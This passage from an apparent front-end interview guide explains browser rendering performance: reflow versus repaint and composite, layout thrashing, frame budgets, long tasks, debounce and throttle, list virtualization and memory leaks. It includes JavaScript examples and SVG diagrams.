- **Layout thrashing** — interleaving layout *reads* (`offsetHeight`) and *writes* (style changes) in a loop, forcing synchronous reflow each iteration.
- **Forced synchronous layout** — reading a layout property after a write, making the browser reflow *now* instead of batching.
- **Frame budget** — ~16.6ms at 60fps; your JS + style + layout + paint must fit or you drop frames.
- **Long task** — any main-thread task over 50ms; blocks input and animation. Measured by the Long Tasks API.
- **Debounce** — run a function only after activity stops for N ms (e.g. search-as-you-type).
- **Throttle** — run a function at most once per N ms (e.g. scroll handler).
- **Virtualization/windowing** — render only the visible rows of a long list plus a small buffer, recycling nodes as you scroll.
- **Detached DOM** — nodes removed from the document but still referenced by JS, so they can't be garbage-collected.
- **rAF (`requestAnimationFrame`)** — schedules a callback to run just before the next paint; the right place for visual updates.

**Why interviewers ask this**

Runtime performance separates engineers who understand the browser from those who only understand their framework. A junior says "it's slow, add `useMemo`"; a senior says "the scroll handler reads `offsetTop` in a loop, forcing a reflow per frame — batch the reads, then write." The signal is whether you can name *which* pipeline stage a given change hits, and whether you reach for the right tool (rAF for visual work, debounce vs throttle correctly, Web Worker for CPU work, virtualization for long lists) instead of cargo-culting memoization. The memory-leak questions test whether you know the JS heap is finite and that "it works on my machine" hides listeners and timers that accumulate over a long session. Getting "reflow vs repaint vs composite" crisp, and being able to diagnose a janky scroll from a DevTools flame chart, is a strong senior tell.

**Common confusions**

- "Repaint and reflow are the same" — no. Reflow recomputes geometry (expensive); repaint just refills pixels. Changing `color` repaints; changing `width` reflows *and* repaints.
- "`transform: translate` moves the element like `top`/`left`" — visually yes, but `transform` can be composite-only (no layout/paint), while `top`/`left` trigger reflow. That's the whole reason to animate with `transform`.
- "Debounce and throttle are interchangeable" — debounce waits for a pause (final value matters); throttle caps the rate (steady updates matter). Using debounce for a scroll handler makes it fire only after scrolling *stops*.
- "`setTimeout(fn, 0)` yields to the browser fully" — it schedules a macrotask, but a long synchronous chunk still blocks; you must actually split the work.
- "GC means I can't leak memory" — you leak whenever something reachable holds a reference you forgot: a listener, an interval, a closure, a global.
- "Virtualization is premature optimization" — for 10 rows yes; for 10,000 rows, rendering them all is the bug.

**What follows from this topic**

This is the runtime half of web performance. The rendering-pipeline vocabulary here (layout/paint/composite) is the same pipeline the critical-rendering-path and loading topics describe — the difference is *when* it runs. The frame-budget and long-task ideas connect directly to **INP** in the Core Web Vitals topic (a long task is why your click feels slow) and to the **event loop** (long tasks block the queue; rAF and microtasks are how you schedule around them). Web Workers reappear under Web APIs. Once you can reason about main-thread cost, the Measurement topic teaches you to *quantify* it before you touch anything.

### Q1. What's the difference between reflow, repaint, and composite? Which is cheapest?

Three stages of the rendering pipeline that run *after* your JS changes the page:

| Stage | What it does | Triggered by | Cost |
|---|---|---|---|
| **Reflow (layout)** | Recomputes geometry — position and size of boxes | `width`, `height`, `top`, `font-size`, adding/removing DOM, reading `offsetHeight` | Highest — can cascade to the whole document |
| **Repaint** | Refills pixels for already-positioned elements | `color`, `background`, `visibility`, `box-shadow` | Medium — main thread, per-layer |
| **Composite** | Assembles painted layers on the GPU | `transform`, `opacity` (on a promoted layer) | Lowest — often off the main thread |

The pipeline is a waterfall: **layout → paint → composite**. A reflow forces the stages below it (you moved a box, so it must be repainted and recomposited). A repaint forces composite but skips layout. A composite-only change skips both — which is why you animate with `transform` and `opacity`, not `left`/`top`/`width`.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 230" role="img" aria-label="Changing width reruns layout, paint and composite, color skips layout, transform runs composite only" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">What you change decides how much reruns</text>
  <text x="186" y="42" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Layout</text>
  <text x="268" y="42" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Paint</text>
  <text x="350" y="42" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Composite</text>
  <text x="14" y="66" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">width, top</text>
  <text x="14" y="82" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">geometry</text>
  <rect x="149" y="52" width="74" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="186.0" y="73.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">runs</text>
  <rect x="231" y="52" width="74" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="268.0" y="73.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">runs</text>
  <rect x="313" y="52" width="74" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="350.0" y="73.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">runs</text>
  <text x="14" y="112" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">color, background</text>
  <text x="14" y="128" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">pixels</text>
  <rect x="149" y="98" width="74" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="186.0" y="119.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">skipped</text>
  <rect x="231" y="98" width="74" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="268.0" y="119.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">runs</text>
  <rect x="313" y="98" width="74" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="350.0" y="119.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">runs</text>
  <text x="14" y="158" text-anchor="start" font-size="12.5" font-weight="600" fill="var(--accent)">transform, opacity</text>
  <text x="14" y="174" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">on its own layer</text>
  <rect x="149" y="144" width="74" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="186.0" y="165.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">skipped</text>
  <rect x="231" y="144" width="74" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="268.0" y="165.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">skipped</text>
  <rect x="313" y="144" width="74" height="34" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="350.0" y="165.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">runs</text>
  <text x="200" y="205" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">A change forces every stage to its right.</text>
  <text x="200" y="222" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Animate with the bottom row.</text>
</svg>
```

Rule of thumb: **avoid reflow in hot paths** (scroll, animation, resize). If you must animate position, use `transform: translate()`.

### Q2. What is layout thrashing? Show a bad example and fix it.

Layout thrashing is repeatedly forcing **synchronous layout** by interleaving reads and writes of layout properties. Each read (`offsetHeight`, `getBoundingClientRect`, `scrollTop`) after a write forces the browser to reflow *immediately* so it can return a correct value — instead of batching all writes and reflowing once.

```javascript
// BAD — reflows once per iteration (read forces layout after each write)
const boxes = document.querySelectorAll('.box');
for (const box of boxes) {
  const w = box.offsetWidth;        // READ  — forces layout
  box.style.width = w + 10 + 'px';  // WRITE — invalidates layout
}
```

The fix is to **batch all reads, then all writes**:

```javascript
// GOOD — one reflow total
const boxes = document.querySelectorAll('.box');
const widths = [...boxes].map(b => b.offsetWidth);   // all READS first
boxes.forEach((b, i) => {                             // then all WRITES
  b.style.width = widths[i] + 10 + 'px';
});
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 236" role="img" aria-label="Interleaved reads and writes force a layout per box, batched reads then writes need one" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Three boxes resized: 3 layouts or 1</text>
  <text x="14" y="42" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Interleaved in a loop</text>
  <rect x="12" y="52" width="39" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="31.5" y="72.2" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">read</text>
  <rect x="54" y="52" width="39" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="73.5" y="72.2" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">write</text>
  <rect x="96" y="52" width="39" height="32" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="115.5" y="72.2" text-anchor="middle" font-size="10" fill="currentColor" fill-opacity=".85">layout</text>
  <rect x="138" y="52" width="39" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="157.5" y="72.2" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">read</text>
  <rect x="180" y="52" width="39" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="199.5" y="72.2" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">write</text>
  <rect x="222" y="52" width="39" height="32" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="241.5" y="72.2" text-anchor="middle" font-size="10" fill="currentColor" fill-opacity=".85">layout</text>
  <rect x="264" y="52" width="39" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="283.5" y="72.2" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">read</text>
  <rect x="306" y="52" width="39" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="325.5" y="72.2" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">write</text>
  <rect x="348" y="52" width="39" height="32" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="367.5" y="72.2" text-anchor="middle" font-size="10" fill="currentColor" fill-opacity=".85">layout</text>
  <text x="14" y="102" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">Each read after a write forces a layout at once.</text>
  <text x="14" y="138" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">All reads, then all writes</text>
  <rect x="12" y="148" width="39" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="31.5" y="168.2" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">read</text>
  <rect x="54" y="148" width="39" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="73.5" y="168.2" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">read</text>
  <rect x="96" y="148" width="39" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="115.5" y="168.2" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">read</text>
  <rect x="138" y="148" width="39" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="157.5" y="168.2" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">write</text>
  <rect x="180" y="148" width="39" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="199.5" y="168.2" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">write</text>
  <rect x="222" y="148" width="39" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="241.5" y="168.2" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">write</text>
  <rect x="264" y="148" width="39" height="32" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="283.5" y="168.2" text-anchor="middle" font-size="10" fill="currentColor" fill-opacity=".85">layout</text>
  <text x="314" y="168" text-anchor="start" font-size="11.5" fill="var(--accent)">one layout</text>
  <text x="200" y="211" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The browser batches the writes and lays out once,</text>
  <text x="200" y="228" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">before the next paint.</text>
</svg>
```

For animations, do the writes inside `requestAnimationFrame` so they land right before paint. Libraries like FastDOM formalize this read/write batching. In DevTools, layout thrashing shows up as repeated purple "Layout" bars in the Performance panel, often flagged "Forced reflow is a likely performance bottleneck."

### Q3. Why is `transform`/`opacity` faster to animate than `top`/`left`/`width`?

Because they can be handled by the **compositor thread on the GPU** without touching layout or paint. When you animate `left`, every frame triggers a reflow (recompute geometry) and repaint (refill pixels) on the main thread. When you animate `transform: translateX()`, the element is already painted into its own layer; the compositor just re-positions that texture on the GPU — no layout, no paint, no main-thread work.

```css
/* Janky — reflow + repaint every frame on the main thread */
.slide { transition: left 300ms; }

/* Smooth — composite-only, runs on the GPU */
.slide { transition: transform 300ms; }
```

To hint the browser to promote an element to its own layer, use `will-change: transform` (or the older `transform: translateZ(0)` hack) — but sparingly, because each layer costs GPU memory and too many layers hurt more than they help. Only `transform` and `opacity` are reliably composite-only; animating `box-shadow` or `background` still repaints.

### Q4. Walk through the 16.6ms frame budget. What has to happen in one frame?

At 60fps you get **1000 / 60 ≈ 16.6ms** per frame. In that window the main thread must fit everything needed to produce the next frame:

```text
|<----------------- ~16.6ms frame budget ----------------->|
[ Input handlers ][ rAF callbacks ][ Style ][ Layout ][ Paint ][ Composite ]
       JS               JS           browser recalc work        GPU
```

If your JavaScript (input handlers + timers + rAF) eats 10ms, the browser has ~6ms left for style/layout/paint/composite. Exceed the budget and the frame is **dropped** — the previous frame stays on screen longer, which the user sees as jank/stutter. On a 120Hz display the budget shrinks to ~8.3ms.

Practical implications: keep per-frame JS well under ~10ms; do visual updates in `requestAnimationFrame` so they align with the frame; move non-visual heavy work off the frame (Web Worker, or chunk it across frames); avoid forcing layout in the frame. You don't need to hit 16.6ms on *every* frame, but sustained overruns during scroll or animation are exactly what "janky" means.

### Q5. What is a long task and how do you break one up?

A **long task** is any single main-thread task that runs over **50ms**. While it runs, nothing else can — clicks queue up, animations freeze, input feels dead. Long tasks are the main cause of poor **INP**. You can observe them:

```javascript
new PerformanceObserver((list) => {
  for (const entry of list.getEntries()) {
    console.log('Long task:', entry.duration, 'ms');
  }
}).observe({ type: 'longtask', buffered: true });
```

To break one up, **yield to the main thread** so the browser can handle input and paint between chunks:

```javascript
// Yield helper — lets pending input/render run, then continues
function yieldToMain() {
  return new Promise(resolve => setTimeout(resolve, 0));
}

async function processAll(items) {
  for (let i = 0; i < items.length; i++) {
    doWork(items[i]);
    if (i % 100 === 0) await yieldToMain();  // yield every 100 items
  }
}
```

Better options where available: **`scheduler.yield()`** (yields but keeps priority so your task resumes before other queued work) and **`scheduler.postTask()`** for prioritized scheduling. For pure CPU work with no DOM access (parsing, image processing, crypto), move it entirely to a **Web Worker** so the main thread never blocks.

### Q6. Debounce vs throttle — what's the difference and when do you use each?

Both limit how often a function runs, but with opposite timing:

- **Debounce** — wait until activity *stops* for N ms, then run once. Use when only the **final** value matters: search-as-you-type, autosave, resize-then-recompute.
- **Throttle** — run at most once per N ms *during* activity. Use when you want **steady updates**: scroll position, mousemove, drag, firing analytics.

```javascript
function debounce(fn, delay) {
  let t;
  return (...args) => {
    clearTimeout(t);
    t = setTimeout(() => fn(...args), delay);   // resets on every call
  };
}

function throttle(fn, limit) {
  let waiting = false;
  return (...args) => {
    if (waiting) return;
    fn(...args);
    waiting = true;
    setTimeout(() => (waiting = false), limit); // ignores calls during window
  };
}

searchInput.addEventListener('input', debounce(query, 300));   // fire after typing pauses
window.addEventListener('scroll', throttle(updateHeader, 100)); // fire ~every 100ms while scrolling
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 232" role="img" aria-label="Twelve events 80 milliseconds apart: debounce with 300 runs once after they stop, throttle with 300 runs three times during them" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">The same burst, debounced and throttled</text>
  <text x="14" y="54" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">events</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="88.0,50.0 388.0,50.0"/>
  <circle cx="92.0" cy="50" r="4" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <circle cx="110.8" cy="50" r="4" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <circle cx="129.6" cy="50" r="4" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <circle cx="148.4" cy="50" r="4" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <circle cx="167.2" cy="50" r="4" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <circle cx="186.0" cy="50" r="4" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <circle cx="204.8" cy="50" r="4" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <circle cx="223.6" cy="50" r="4" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <circle cx="242.4" cy="50" r="4" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <circle cx="261.2" cy="50" r="4" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <circle cx="280.0" cy="50" r="4" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <circle cx="298.8" cy="50" r="4" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <text x="14" y="104" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">throttle</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="88.0,100.0 388.0,100.0"/>
  <circle cx="92.0" cy="100" r="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.4"/>
  <circle cx="167.2" cy="100" r="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.4"/>
  <circle cx="242.4" cy="100" r="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.4"/>
  <text x="92" y="124" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">runs during the burst, 300 ms or more apart</text>
  <text x="14" y="160" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">debounce</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="88.0,156.0 388.0,156.0"/>
  <circle cx="369.3" cy="156" r="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.4"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="305.8,146.0 362.3,146.0"/>
  <path d="M369.3,146.0L362.3,150.0L362.3,142.0Z" fill="currentColor" fill-opacity=".75"/>
  <path d="M298.8,146.0L305.8,142.0L305.8,150.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="334.04999999999995" y="140" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">300 ms quiet</text>
  <text x="92" y="180" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">every event restarts the wait</text>
  <text x="200" y="207" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">12 events, 80 ms apart, N = 300 ms for both.</text>
  <text x="200" y="224" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Throttle for scroll, debounce for search-as-you-type.</text>
</svg>
```

Mnemonic: debounce = "do it when they're *done*"; throttle = "do it on a *schedule*". Using debounce for a scroll handler is a classic bug — the header only updates after scrolling *stops*.

### Q7. You have a list of 50,000 rows and scrolling is janky. How do you fix it?

Don't render 50,000 DOM nodes. Use **list virtualization (windowing)**: render only the rows currently in the viewport plus a small buffer, and recycle nodes as the user scrolls. The DOM stays at ~20-30 nodes regardless of list length.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 276" role="img" aria-label="A tall spacer stands for all rows, and only the rows in the viewport plus a buffer are real nodes" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Virtualization: draw only the window</text>
  <rect x="30" y="34" width="130" height="196" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="38" y="90" width="114" height="12" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <rect x="38" y="105" width="114" height="12" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <rect x="38" y="120" width="114" height="12" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <rect x="38" y="135" width="114" height="12" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <rect x="38" y="150" width="114" height="12" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <rect x="38" y="165" width="114" height="12" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="22.0,87.0 168.0,87.0"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="22.0,165.0 168.0,165.0"/>
  <text x="95" y="64" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">no nodes here</text>
  <text x="95" y="205" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">no nodes here</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="176.0,41.0 176.0,80.0"/>
  <path d="M176.0,87.0L172.0,80.0L180.0,80.0Z" fill="currentColor" fill-opacity=".75"/>
  <path d="M176.0,34.0L180.0,41.0L172.0,41.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="186" y="64" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">scrollTop</text>
  <text x="186" y="112" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">viewport</text>
  <text x="186" y="129" text-anchor="start" font-size="11.5" fill="var(--accent)">about 20 to 30 real nodes,</text>
  <text x="186" y="145" text-anchor="start" font-size="11.5" fill="var(--accent)">buffer rows included</text>
  <text x="186" y="190" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">spacer height =</text>
  <text x="186" y="207" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">50,000 x rowHeight, so the</text>
  <text x="186" y="223" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">scrollbar looks right</text>
  <text x="200" y="251" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">First row to draw = floor(scrollTop / rowHeight).</text>
  <text x="200" y="268" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The DOM stays small however long the list is.</text>
</svg>
```

The mechanics: a tall spacer element gives the scrollbar the right total height; on scroll you compute which slice of items is visible from `scrollTop / rowHeight` and render just those, absolutely positioned (or translated) to the correct offset.

```javascript
// Sketch: fixed row height, absolute-positioned window
function renderWindow(scrollTop, rowHeight, total, viewportH) {
  const start = Math.floor(scrollTop / rowHeight);
  const count = Math.ceil(viewportH / rowHeight) + 2;   // +2 buffer rows
  const end = Math.min(start + count, total);
  // render items[start..end], each at top = i * rowHeight
  // spacer height = total * rowHeight so the scrollbar is correct
}
```

In practice reach for a library (react-window, TanStack Virtual, or the framework equivalent) — variable row heights and dynamic measurement get fiddly. Pair with a **throttled** scroll handler or an IntersectionObserver, and avoid layout reads inside the scroll handler. Native `content-visibility: auto` can also skip rendering off-screen content with far less code, though with less control over exact windowing.

### Q8. What causes memory leaks in the browser, and how do you find them?

A leak is memory that stays reachable (so GC can't reclaim it) but is no longer needed. The heap grows over a long session until the tab slows or crashes. The usual suspects:

- **Detached DOM nodes** — you removed an element from the document but a JS variable, array, or closure still references it, so the whole subtree stays alive.
- **Forgotten event listeners** — `addEventListener` on `window`/`document` from a component that unmounted; the listener (and everything its closure captures) never gets collected.
- **Uncleared timers** — `setInterval` that's never `clearInterval`'d keeps its callback and captured scope alive forever.
- **Closures capturing large scope** — a returned function that closes over a big array keeps it referenced.
- **Global references / caches** — pushing into a module-level array or Map that's never pruned (an unbounded cache is a leak).
- **Observers** — `IntersectionObserver`/`ResizeObserver`/`MutationObserver` not `disconnect()`ed.

To find them: DevTools **Memory** panel → take a **heap snapshot**, interact, take another, and use "Comparison" to see what grew. Filter by "Detached" to find detached DOM. Use the **Performance monitor** or a timeline recording to watch the JS heap sawtooth — if the baseline climbs after each GC instead of returning flat, you're leaking. The fix is always symmetric cleanup: remove listeners, clear intervals, disconnect observers, null out references (frameworks do this in effect cleanup / `onUnmounted`).

### Q9. Spot the memory leak in this component-style code.

```javascript
function mountWidget(container) {
  const bigData = new Array(1_000_000).fill('x');   // large captured array

  window.addEventListener('resize', onResize);       // never removed
  const id = setInterval(poll, 1000);                // never cleared

  function onResize() { layout(bigData); }
  function poll() { refresh(container); }

  // ... container is later removed from the DOM by the caller
}
```

Three leaks, all because nothing is cleaned up when the widget goes away:

1. **`resize` listener** never removed — `onResize` closes over `bigData` (1M entries) and keeps it alive forever.
2. **`setInterval`** never cleared — `poll` closes over `container`, so even after the caller removes `container` from the DOM it stays referenced (a **detached DOM** leak) and keeps firing.
3. The captured **`bigData`** and **`container`** can never be collected while the listener/timer live.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 236" role="img" aria-label="The window's listener and a running timer still reference the big array and the removed container" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Why the removed widget stays in memory</text>
  <text x="56" y="40" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">still alive</text>
  <text x="320" y="40" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">cannot be collected</text>
  <rect x="8" y="52" width="104" height="36" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="60.0" y="74.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">window</text>
  <rect x="156" y="52" width="80" height="36" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="196.0" y="74.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">onResize</text>
  <rect x="276" y="52" width="112" height="36" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="332.0" y="74.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">bigData</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="112.0,70.0 149.0,70.0"/>
  <path d="M156.0,70.0L149.0,74.0L149.0,66.0Z" fill="var(--accent)"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="236.0,70.0 269.0,70.0"/>
  <path d="M276.0,70.0L269.0,74.0L269.0,66.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="8" y="120" width="104" height="36" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="60.0" y="142.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">live timer</text>
  <rect x="156" y="120" width="80" height="36" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="196.0" y="142.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">poll</text>
  <rect x="276" y="120" width="112" height="36" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="332.0" y="142.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">container</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="112.0,138.0 149.0,138.0"/>
